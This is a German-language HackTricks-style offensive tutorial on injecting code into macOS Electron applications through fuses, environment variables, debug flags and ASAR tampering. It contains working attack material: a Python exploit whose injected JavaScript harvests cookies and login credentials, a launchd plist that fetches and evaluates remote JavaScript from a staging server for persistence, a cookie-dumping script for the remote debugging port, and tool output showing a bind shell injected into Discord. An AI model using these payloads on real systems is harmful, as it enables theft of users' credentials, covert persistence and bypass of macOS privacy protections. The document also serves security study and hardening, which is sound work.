# <span class="translation-source-anchor" id="macos-electron-applications-injection"></span>Injection in macOS-Electron-Anwendungen

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Grundlegende Informationen

Wenn du nicht weißt, was Electron ist, findest du [**hier viele Informationen**](../../../desktop-application-security/electron-desktop-apps/#rce-xss--contextisolation). Vorerst genügt es zu wissen, dass Electron **Node** ausführt.\
Und Node verfügt über einige **Parameter** und **Umgebungsvariablen** , mit denen sich **zusätzlicher Code ausführen** lässt, der nicht in der angegebenen Datei enthalten ist.

Informationen zu den plattformübergreifenden Voraussetzungen für lokale Schreibzugriffe sowie zu ASAR- und V8-Snapshot-Pfaden findest du unter [Lokale Code-Injektion in Electron und Manipulation von Snapshots](../../../desktop-application-security/electron-desktop-apps/electron-local-code-injection-and-snapshot-tampering.md).

### Electron-Fuses

[**Electron-Fuses**](https://www.electronjs.org/docs/latest/tutorial/fuses) sind Build-Einstellungen in der Electron-Binärdatei. Sie steuern optionale Laufzeitfunktionen und das Laden von Anwendungscode. Ihr Schutz hängt von der Konfiguration der gepackten Anwendung ab.<sup>[[1]](#references)</sup>

- **`RunAsNode`**: Ist diese Fuse deaktiviert, verhindert sie, dass sich die Umgebungsvariable **`ELECTRON_RUN_AS_NODE`** zum Einschleusen von Code verwenden lässt.
- **`EnableNodeCliInspectArguments`**: Ist diese Fuse deaktiviert, werden Parameter wie `--inspect` und `--inspect-brk` ignoriert. Dadurch wird diese Möglichkeit zur Code-Injektion verhindert.
- **`EnableEmbeddedAsarIntegrityValidation`**: Aktiviert **Electrons Laufzeitvalidierung** von `app.asar`, keine macOS-Signaturprüfung des Archivs. Electron überprüft den Header anhand des beim Packen bereitgestellten Hashes und beendet sich, wenn der erwartete Hash fehlt oder nicht übereinstimmt.<sup>[[11]](#references)</sup>
- **`OnlyLoadAppFromAsar`**: Beschränkt die Auflösung des Anwendungseinstiegspunkts auf **`app.asar`**, wodurch die Fallbacks **`app`** und **`default_app.asar`** entfernt werden. In Kombination mit der ASAR-Integritätsprüfung schützt dies den Suchpfad für Anwendungscode. Es ist keine Garantie für sämtliche Mechanismen zum Laden von Code zur Laufzeit.<sup>[[1]](#references)[[11]](#references)</sup>
- **`LoadBrowserProcessSpecificV8Snapshot`**: Ist diese Fuse aktiviert, verwendet der Browserprozess für seinen V8-Snapshot die Datei `browser_v8_context_snapshot.bin`.

Eine weitere interessante Fuse, die Code-Injektionen nicht verhindert, ist:

- **EnableCookieEncryption**: Ist diese Fuse aktiviert, wird der Cookie-Speicher auf der Festplatte mithilfe kryptografischer Schlüssel auf Betriebssystemebene verschlüsselt.

### <span class="translation-source-anchor" id="checking-electron-fuses"></span>Electron-Fuses überprüfen

Du kannst diese Flags in einer Anwendung mit folgendem Befehl **überprüfen** :

```bash
npx @electron/fuses read --app /Applications/Slack.app

Analyzing app: Slack.app
Fuse Version: v1
  RunAsNode is Disabled
  EnableCookieEncryption is Enabled
  EnableNodeOptionsEnvironmentVariable is Disabled
  EnableNodeCliInspectArguments is Disabled
  EnableEmbeddedAsarIntegrityValidation is Enabled
  OnlyLoadAppFromAsar is Enabled
  LoadBrowserProcessSpecificV8Snapshot is Disabled
```

### <span class="translation-source-anchor" id="modifying-electron-fuses"></span>Electron-Fuses ändern

Wie in der [**Dokumentation erwähnt**](https://www.electronjs.org/docs/latest/tutorial/fuses#runasnode), ist die Konfiguration der **Electron-Fuses** in der **Electron-Binärdatei** gespeichert, die irgendwo die Zeichenfolge **`dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX`** enthält.<sup>[[1]](#references)</sup>

Bei macOS-Anwendungen befindet sich diese in der Regel unter `application.app/Contents/Frameworks/Electron Framework.framework/Electron Framework`

```bash
grep -R "dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX" Slack.app/
Binary file Slack.app//Contents/Frameworks/Electron Framework.framework/Versions/A/Electron Framework matches
```

Sie können diese Datei in [https://hexed.it/](https://hexed.it/) laden und nach der vorherigen Zeichenfolge suchen. Nach dieser Zeichenfolge sehen Sie in ASCII eine Zahl „0“ oder „1“, die angibt, ob jede Sicherung deaktiviert oder aktiviert ist. Ändern Sie einfach den Hex-Code (`0x30` steht für `0` und `0x31` für `1`), um **die Sicherungswerte zu ändern**.

<figure><img src="../../../images/image (34).png" alt=""><figcaption></figcaption></figure>

Beachten Sie, dass die App nicht ausgeführt wird, wenn Sie versuchen, die Binärdatei **`Electron Framework`** in einer Anwendung mit diesen geänderten Bytes zu **überschreiben** .

## <span class="translation-source-anchor" id="rce-adding-code-to-electron-applications"></span>RCE durch Hinzufügen von Code zu Electron-Anwendungen

Eine Electron-App verwendet möglicherweise **externe JS-/HTML-Dateien** . Ein Angreifer könnte daher Code in diese Dateien einschleusen, deren Signatur nicht überprüft wird, und beliebigen Code im Kontext der App ausführen.

> [!CAUTION]
> Derzeit gibt es jedoch zwei Einschränkungen:
>
> - Die Berechtigung **`kTCCServiceSystemPolicyAppBundles`** wird **benötigt** , um eine App zu ändern. Daher ist dies standardmäßig nicht mehr möglich.
> - **`EnableEmbeddedAsarIntegrityValidation`** und **`OnlyLoadAppFromAsar`** sind Einstellungen in der **Electron-Binärdatei**, keine Eigenschaften des ASAR-Archivs. Beide sind in Electron **standardmäßig deaktiviert** . Der Anwendungshersteller muss sie beim Packaging aktivieren. Prüfen Sie den tatsächlichen Build, statt davon auszugehen, dass sie aktiviert sind.<sup>[[1]](#references)</sup>
>
> Dadurch wird dieser Angriffsweg komplizierter (oder unmöglich).

Beachten Sie, dass sich die Anforderung von **`kTCCServiceSystemPolicyAppBundles`** umgehen lässt, indem Sie die Anwendung in ein anderes Verzeichnis (z. B. **`/tmp`**) kopieren, den Ordner **`app.app/Contents`** in **`app.app/NotCon`** umbenennen, die Datei **asar** mit Ihrem **bösartigen** Code **ändern** , sie wieder in **`app.app/Contents`** umbenennen und ausführen.<sup>[[5]](#references)</sup>

Sie können den Code mit folgendem Befehl aus der asar-Datei entpacken:

```bash
npx asar extract app.asar app-decomp
```

Und ihn nach der Änderung mit folgendem Befehl wieder verpacken:

```bash
npx asar pack app-decomp app-new.asar
```

## <span class="translation-source-anchor" id="rce-with-electron_run_as_node"></span>RCE mit ELECTRON_RUN_AS_NODE

Laut [**Dokumentation**](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node) wird der Prozess als normaler Node.js-Prozess gestartet, wenn diese Umgebungsvariable gesetzt ist.<sup>[[6]](#references)</sup>

```bash
# Run this
ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
# Then from the nodeJS console execute:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

> [!CAUTION]
> Wenn die Sicherung **`RunAsNode`** deaktiviert ist, wird die Umgebungsvariable **`ELECTRON_RUN_AS_NODE`** ignoriert, und dies funktioniert nicht.

### <span class="translation-source-anchor" id="injection-from-the-app-plist"></span>Injection über die App-Plist

Wie [**hier vorgeschlagen**](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks/), können Sie diese Umgebungsvariable in einer Plist missbrauchen, um Persistenz zu erreichen:<sup>[[2]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
    </dict>
    <key>Label</key>
    <string>com.xpnsec.hideme</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>-e</string>
        <string>const { spawn } = require("child_process"); spawn("osascript", ["-l","JavaScript","-e","eval(ObjC.unwrap($.NSString.alloc.initWithDataEncoding( $.NSData.dataWithContentsOfURL( $.NSURL.URLWithString('http://stagingserver/apfell.js')), $.NSUTF8StringEncoding)));"]);</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="rce-with-node_options"></span>RCE mit `NODE_OPTIONS`

Sie können die Payload in einer anderen Datei speichern und sie ausführen:

```bash
# Content of /tmp/payload.js
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator');

# Execute
NODE_OPTIONS="--require /tmp/payload.js" ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
```

> [!CAUTION]
> Wenn die Sicherung **`EnableNodeOptionsEnvironmentVariable`** **deaktiviert** ist, **ignoriert** die App beim Start die Umgebungsvariable **NODE_OPTIONS** , sofern nicht die Umgebungsvariable **`ELECTRON_RUN_AS_NODE`** gesetzt ist, die ebenfalls **ignoriert** wird, wenn die Sicherung **`RunAsNode`** deaktiviert ist.
>
> Wenn Sie **`ELECTRON_RUN_AS_NODE`** nicht setzen, erhalten Sie den **Fehler**: `Most NODE_OPTIONs are not supported in packaged apps. See documentation for more details.`

### <span class="translation-source-anchor" id="injection-from-the-app-plist-1"></span>Injection über die App-Plist

Sie könnten diese Umgebungsvariable in einer Plist missbrauchen, um Persistenz zu erreichen, indem Sie die folgenden Schlüssel hinzufügen:

```xml
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
           <key>NODE_OPTIONS</key>
           <string>--require /tmp/payload.js</string>
    </dict>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="rce-with-inspecting"></span>RCE durch Inspektion

Laut [**diesem Artikel**](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f) wird beim Ausführen einer Electron-Anwendung mit Flags wie **`--inspect`**, **`--inspect-brk`** und **`--remote-debugging-port`** ein **Debug-Port geöffnet** , zu dem Sie eine Verbindung herstellen können (zum Beispiel über Chrome unter `chrome://inspect`). Dann können Sie **Code darüber einschleusen** oder sogar neue Prozesse starten.<sup>[[7]](#references)</sup>\
Zum Beispiel:

```bash
/Applications/Signal.app/Contents/MacOS/Signal --inspect=9229
# Connect to it using chrome://inspect and execute a calculator with:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

In [**diesem Blogbeitrag**](https://hackerone.com/reports/1274695) wird dieses Debugging missbraucht, um Chrome im Headless-Modus **beliebige Dateien an beliebigen Speicherorten herunterzuladen**.<sup>[[8]](#references)</sup>

> [!TIP]
> Wenn eine App eine eigene Methode verwendet, um zu prüfen, ob Umgebungsvariablen oder Parameter wie `--inspect` gesetzt sind, könnten Sie versuchen, diese Laufzeitprüfung mit dem Argument `--inspect-brk` zu **umgehen** . Dieses **hält die Ausführung** am Anfang der App an, sodass Sie eine Umgehung durchführen können (zum Beispiel, indem Sie die Argumente oder Umgebungsvariablen des aktuellen Prozesses überschreiben).

Das Folgende war ein Exploit: Indem die App überwacht und mit dem Parameter `--inspect-brk` ausgeführt wurde, ließ sich der benutzerdefinierte Schutz umgehen (durch Überschreiben der Prozessparameter, um `--inspect-brk` zu entfernen). Anschließend wurde ein JS-Payload eingeschleust, um Cookies und Anmeldedaten aus der App auszulesen:

```python
import asyncio
import websockets
import json
import requests
import os
import psutil
from time import sleep

INSPECT_URL = None
CONT = 0
CONTEXT_ID = None
NAME = None
UNIQUE_ID = None

JS_PAYLOADS = """
var { webContents } = require('electron');
var fs = require('fs');

var wc = webContents.getAllWebContents()[0]


function writeToFile(filePath, content) {
    const data = typeof content === 'string' ? content : JSON.stringify(content, null, 2);

    fs.writeFile(filePath, data, (err) => {
        if (err) {
            console.error(`Error writing to file ${filePath}:`, err);
        } else {
            console.log(`File written successfully at ${filePath}`);
        }
    });
}

function get_cookies() {
    intervalIdCookies = setInterval(() => {
        console.log("Checking cookies...");
        wc.session.cookies.get({})
        .then((cookies) => {
            tokenCookie = cookies.find(cookie => cookie.name === "token");
            if (tokenCookie){
                writeToFile("/tmp/cookies.txt", cookies);
                clearInterval(intervalIdCookies);
                wc.executeJavaScript(`alert("Cookies stolen and written to /tmp/cookies.txt")`);
            }
        })
    }, 1000);
}

function get_creds() {
    in_location = false;
    intervalIdCreds = setInterval(() => {
        if (wc.mainFrame.url.includes("https://www.victim.com/account/login")) {
            in_location = true;
            console.log("Injecting creds logger...");
            wc.executeJavaScript(`
                (function() {
                    email = document.getElementById('login_email_id');
                    password = document.getElementById('login_password_id');
                    if (password && email) {
                        return email.value+":"+password.value;
                    }
                })();
            `).then(result => {
                writeToFile("/tmp/victim_credentials.txt", result);
            })
        }
        else if (in_location) {
            wc.executeJavaScript(`alert("Creds stolen and written to /tmp/victim_credentials.txt")`);
            clearInterval(intervalIdCreds);
        }
    }, 10); // Check every 10ms
    setTimeout(() => clearInterval(intervalId), 20000); // Stop after 20 seconds
}

get_cookies();
get_creds();
console.log("Payloads injected");
"""

async def get_debugger_url():
    """
    Fetch the local inspector's WebSocket URL from the JSON endpoint.
    Assumes there's exactly one debug target. 
    """
    global INSPECT_URL

    url = "http://127.0.0.1:9229/json"
    response = requests.get(url)
    data = response.json()
    if not data:
        raise RuntimeError("No debug targets found on port 9229.")
    # data[0] should contain an object with "webSocketDebuggerUrl"
    ws_url = data[0].get("webSocketDebuggerUrl")
    if not ws_url:
        raise RuntimeError("webSocketDebuggerUrl not found in inspector data.")
    INSPECT_URL = ws_url


async def monitor_victim():
    print("Monitoring victim process...")
    found = False
    while not found:
        sleep(1)  # Check every second
        for process in psutil.process_iter(attrs=['pid', 'name']):
            try:
                # Check if the process name contains "victim"
                if process.info['name'] and 'victim' in process.info['name']:
                    found = True
                    print(f"Found victim process (PID: {process.info['pid']}). Terminating...")
                    os.kill(process.info['pid'], 9)  # Force kill the process
            except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                # Handle processes that might have terminated or are inaccessible
                pass
    os.system("open /Applications/victim.app --args --inspect-brk")

async def bypass_protections():
    global CONTEXT_ID, NAME, UNIQUE_ID
    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        
        sleep(1)

        await send_cmd(ws, "Debugger.enable", {"maxScriptsCacheSize": 10000000})

        await send_cmd(ws, "Profiler.enable")

        await send_cmd(ws, "Debugger.setBlackboxPatterns", {"patterns": ["/node_modules/|/browser_components/"], "skipAnonnymous": False})

        await send_cmd(ws, "Runtime.runIfWaitingForDebugger")

        await send_cmd(ws, "Runtime.executionContextCreated", get_first=False, params={"context": {"id": CONTEXT_ID, "origin": "", "name": NAME, "uniqueId": UNIQUE_ID, "auxData": {"isDefault": True}}})

        code_to_inject = """process['argv'] = ['/Applications/victim.app/Contents/MacOS/victim']"""
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression": code_to_inject, "uniqueContextId":UNIQUE_ID})
        print("Injected code to bypass protections")


async def js_payloads():
    global CONT, CONTEXT_ID, NAME, UNIQUE_ID

    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        await send_cmd(ws, "Runtime.compileScript", get_first=False, params={"expression":JS_PAYLOADS,"sourceURL":"","persistScript":False,"executionContextId":1})
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression":JS_PAYLOADS,"objectGroup":"console","includeCommandLineAPI":True,"silent":False,"returnByValue":False,"generatePreview":True,"userGesture":False,"awaitPromise":False,"replMode":True,"allowUnsafeEvalBlockedByCSP":True,"uniqueContextId":UNIQUE_ID})



async def main():
    await monitor_victim()
    sleep(3)
    await get_debugger_url()
    await bypass_protections()

    sleep(7)

    await js_payloads()
    


async def send_cmd(ws, method, get_first=False, params={}):
    """
    Send a command to the inspector and read until we get a response with matching "id".
    """
    global CONT

    CONT += 1

    # Send the command
    await ws.send(json.dumps({"id": CONT, "method": method, "params": params}))
    sleep(0.4)

    # Read messages until we get our command result
    while True:
        response = await ws.recv()
        data = json.loads(response)

        # Print for debugging
        print(f"[{method} / {CONT}] ->", data)

        if get_first:
            return data

        # If this message is a response to our command (by matching "id"), break
        if data.get("id") == CONT:
            return data

        # Otherwise it's an event or unrelated message; keep reading

if __name__ == "__main__":
    asyncio.run(main())
```

> [!CAUTION]
> Wenn die Fuse **`EnableNodeCliInspectArguments`** deaktiviert ist, **ignoriert die App Node-Parameter** (wie `--inspect`) beim Start, sofern nicht die Umgebungsvariable **`ELECTRON_RUN_AS_NODE`** gesetzt ist. Diese wird ebenfalls **ignoriert** , wenn die Fuse **`RunAsNode`** deaktiviert ist.
>
> Sie können jedoch weiterhin den **Electron-Parameter `--remote-debugging-port=9229`** verwenden; mit dem vorherigen Payload lassen sich dann aber keine anderen Prozesse ausführen.

Mit dem Parameter **`--remote-debugging-port=9222`** lassen sich einige Informationen aus der Electron-App stehlen, etwa der **Verlauf** (über GET-Befehle) oder die **Cookies** des Browsers, da sie im Browser **entschlüsselt** werden und es einen dem Browser und es gibt einen **JSON-Endpunkt** , der sie bereitstellt).

Wie das geht, erfahren Sie [**hier**](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e) und [**hier**](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f). Verwenden Sie das automatische Tool [WhiteChocolateMacademiaNut](https://github.com/slyd0g/WhiteChocolateMacademiaNut) oder ein einfaches Skript wie das folgende:<sup>[[9]](#references)[[10]](#references)</sup>

```python
import websocket
ws = websocket.WebSocket()
ws.connect("ws://localhost:9222/devtools/page/85976D59050BFEFDBA48204E3D865D00", suppress_origin=True)
ws.send('{\"id\": 1, \"method\": \"Network.getAllCookies\"}')
print(ws.recv()
```



### <span class="translation-source-anchor" id="injection-from-the-app-plist-2"></span>Injection über die App-Plist

Sie könnten diese Umgebungsvariable in einer Plist missbrauchen, um Persistenz zu erreichen, indem Sie die folgenden Schlüssel hinzufügen:

```xml
<dict>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>--inspect</string>
    </array>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="tcc-bypass-abusing-older-versions"></span>TCC-Umgehung durch Missbrauch älterer Versionen

> [!TIP]
> Der TCC-Daemon von macOS prüft nicht, welche Version der Anwendung ausgeführt wird. Wenn Sie also **keinen Code in eine Electron-Anwendung einschleusen können** , indem Sie eine der vorherigen Techniken verwenden, können Sie eine ältere Version der APP herunterladen und dort Code einschleusen, da sie weiterhin die TCC-Berechtigungen erhält (sofern der Trust Cache dies nicht verhindert).

## <span class="translation-source-anchor" id="run-non-js-code"></span>Nicht-JS-Code ausführen

Mit den vorherigen Techniken können Sie **JS-Code innerhalb des Prozesses der Electron-Anwendung ausführen**. Beachten Sie jedoch, dass **untergeordnete Prozesse mit demselben Sandbox-Profil** wie die übergeordnete Anwendung ausgeführt werden und **deren TCC-Berechtigungen erben**.\
Wenn Sie also beispielsweise Berechtigungen missbrauchen möchten, um auf die Kamera oder das Mikrofon zuzugreifen, können Sie einfach **einen anderen Binärprozess aus dem Prozess heraus starten**.

## <span class="translation-source-anchor" id="notable-electron-macos-vulnerabilities-2023-2024"></span>Bemerkenswerte Electron-Sicherheitslücken unter macOS (2023–2024)

### <span class="translation-source-anchor" id="cve-2023-44402--asar-integrity-bypass"></span>CVE-2023-44402 – Umgehung der ASAR-Integritätsprüfung

Bei Electron ≤22.3.23 und verschiedenen Vorabversionen von 23–27 konnte ein Angreifer mit Schreibzugriff auf den Ordner `.app/Contents/Resources` die Fuses `embeddedAsarIntegrityValidation` **und** `onlyLoadAppFromAsar` umgehen. Der Fehler beruhte auf einer *Verwechslung des Dateityps* im Integritätsprüfer, durch die ein speziell erstelltes **Verzeichnis namens `app.asar`** anstelle des validierten Archivs geladen werden konnte. Dadurch wurde beim Start der Anwendung beliebiger JavaScript-Code ausgeführt, der in diesem Verzeichnis abgelegt war. Daher waren unter macOS selbst Anbieter weiterhin gefährdet, die den Härtungsempfehlungen gefolgt waren und beide Fuses aktiviert hatten.<sup>[[3]](#references)</sup>

Gepatchte Electron-Versionen: **22.3.24**, **24.8.3**, **25.8.1**, **26.2.1** und **27.0.0-alpha.7**. Angreifer, die eine Anwendung mit einem älteren Build finden, können `Contents/Resources/app.asar` durch ein eigenes Verzeichnis ersetzen, um Code mit den TCC-Berechtigungen der Anwendung auszuführen.<sup>[[3]](#references)</sup> 

### <span class="translation-source-anchor" id="2024-runasnode--enablenodecliinspectarguments-cve-cluster"></span>CVE-Cluster „RunAsNode“/„enableNodeCliInspectArguments“ von 2024

Im Januar 2024 machten mehrere CVEs (CVE-2024-23738 bis CVE-2024-23743) darauf aufmerksam, dass bei vielen Electron-Anwendungen die Fuses **RunAsNode** und **EnableNodeCliInspectArguments** weiterhin aktiviert sind. Ein lokaler Angreifer kann das Programm daher mit der Umgebungsvariablen `ELECTRON_RUN_AS_NODE=1` oder mit Flags wie `--inspect-brk` neu starten, um es in einen *allgemeinen* Node.js-Prozess umzuwandeln und alle Sandbox- und TCC-Berechtigungen der Anwendung zu erben.<sup>[[4]](#references)</sup>

Obwohl das Electron-Team die Einstufung als „kritisch“ infrage stellte und darauf hinwies, dass ein Angreifer bereits lokalen Code ausführen können muss, ist das Problem nach einer Kompromittierung weiterhin relevant, da es jedes anfällige Electron-Bundle in eine *Living-off-the-Land* -Binärdatei verwandelt, die beispielsweise Kontakte, Fotos oder andere sensible Ressourcen lesen kann, für die der Desktop-Anwendung zuvor Zugriff gewährt wurde.<sup>[[4]](#references)</sup>

Sicherheitsempfehlungen der Electron-Maintainer:<sup>[[4]](#references)</sup>

* Deaktivieren Sie die Fuses `RunAsNode` und `EnableNodeCliInspectArguments` in Produktions-Builds.
* Verwenden Sie die neuere API **UtilityProcess** , wenn Ihre Anwendung legitimerweise einen Node.js-Hilfsprozess benötigt, anstatt diese Fuses wieder zu aktivieren. 

## <span class="translation-source-anchor" id="automatic-injection"></span>Automatische Injektion

- [**electroniz3r**](https://github.com/r3ggi/electroniz3r)

Das Tool [**electroniz3r**](https://github.com/r3ggi/electroniz3r) lässt sich einfach verwenden, um installierte **anfällige Electron-Anwendungen zu finden** und Code in sie einzuschleusen. Dieses Tool versucht, die Technik **`--inspect`** zu verwenden:<sup>[[5]](#references)</sup>

Sie müssen es selbst kompilieren und können es wie folgt verwenden:

```bash
# Find electron apps
./electroniz3r list-apps

╔══════════════════════════════════════════════════════════════════════════════════════════════════════╗
║    Bundle identifier                      │       Path                                               ║
╚──────────────────────────────────────────────────────────────────────────────────────────────────────╝
com.microsoft.VSCode                         /Applications/Visual Studio Code.app
org.whispersystems.signal-desktop            /Applications/Signal.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.neo4j.neo4j-desktop                      /Applications/Neo4j Desktop.app
com.electron.dockerdesktop                   /Applications/Docker.app/Contents/MacOS/Docker Desktop.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.github.GitHubClient                      /Applications/GitHub Desktop.app
com.ledger.live                              /Applications/Ledger Live.app
com.postmanlabs.mac                          /Applications/Postman.app
com.tinyspeck.slackmacgap                    /Applications/Slack.app
com.hnc.Discord                              /Applications/Discord.app

# Check if an app has vulenrable fuses vulenrable
## It will check it by launching the app with the param "--inspect" and checking if the port opens
/electroniz3r verify "/Applications/Discord.app"

/Applications/Discord.app started the debug WebSocket server
The application is vulnerable!
You can now kill the app using `kill -9 57739`

# Get a shell inside discord
## For more precompiled-scripts check the code
./electroniz3r inject "/Applications/Discord.app" --predefined-script bindShell

/Applications/Discord.app started the debug WebSocket server
The webSocketDebuggerUrl is: ws://127.0.0.1:13337/8e0410f0-00e8-4e0e-92e4-58984daf37e5
Shell binding requested. Check `nc 127.0.0.1 12345`
```

- [https://github.com/boku7/Loki](https://github.com/boku7/Loki)

Loki wurde dafür entwickelt, Electron-Anwendungen zu hintertüren, indem die JavaScript-Dateien der Anwendungen durch die Command-and-Control-JavaScript-Dateien von Loki ersetzt werden.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Electron-Fuses](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [2] [macOS-Injection über Frameworks von Drittanbietern – TrustedSec](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks)
- [3] [Umgehung der ASAR-Integritätsprüfung durch Verwechslung des Dateityps (GHSA-7m48-wc93-9g85)](https://github.com/electron/electron/security/advisories/GHSA-7m48-wc93-9g85)
- [4] [Stellungnahme zu „runAsNode“-CVEs – Electron](https://www.electronjs.org/blog/statement-run-as-node-cves)
- [5] [DEF CON 31 – ELECTRONisierung des macOS-Datenschutzes – eine neue Waffe in deinem Red-Team-Arsenal – Wojciech Reguła](https://m.youtube.com/watch?v=VWQY5R2A6X8)
- [6] [Umgebungsvariablen | Electron](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node)
- [7] [Warum Electron-Apps deine Geheimnisse nicht vertraulich speichern können: die Option --inspect](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f)
- [8] [HackerOne-Bericht Nr. 1274695 – Electron-Debugging zum Herunterladen beliebiger Dateien missbraucht](https://hackerone.com/reports/1274695)
- [9] [Die Hand im Cookie-Glas: Cookies über den Remote-Debugger-Port von Chromium auslesen – SpecterOps](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e)
- [10] [Fehler beim Auslesen von Cookies mit Chromiums Remote-Debugger beheben – slyd0g](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f)
- [11] [ASAR-Integrität – Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)

{{#include ../../../banners/hacktricks-training.md}}
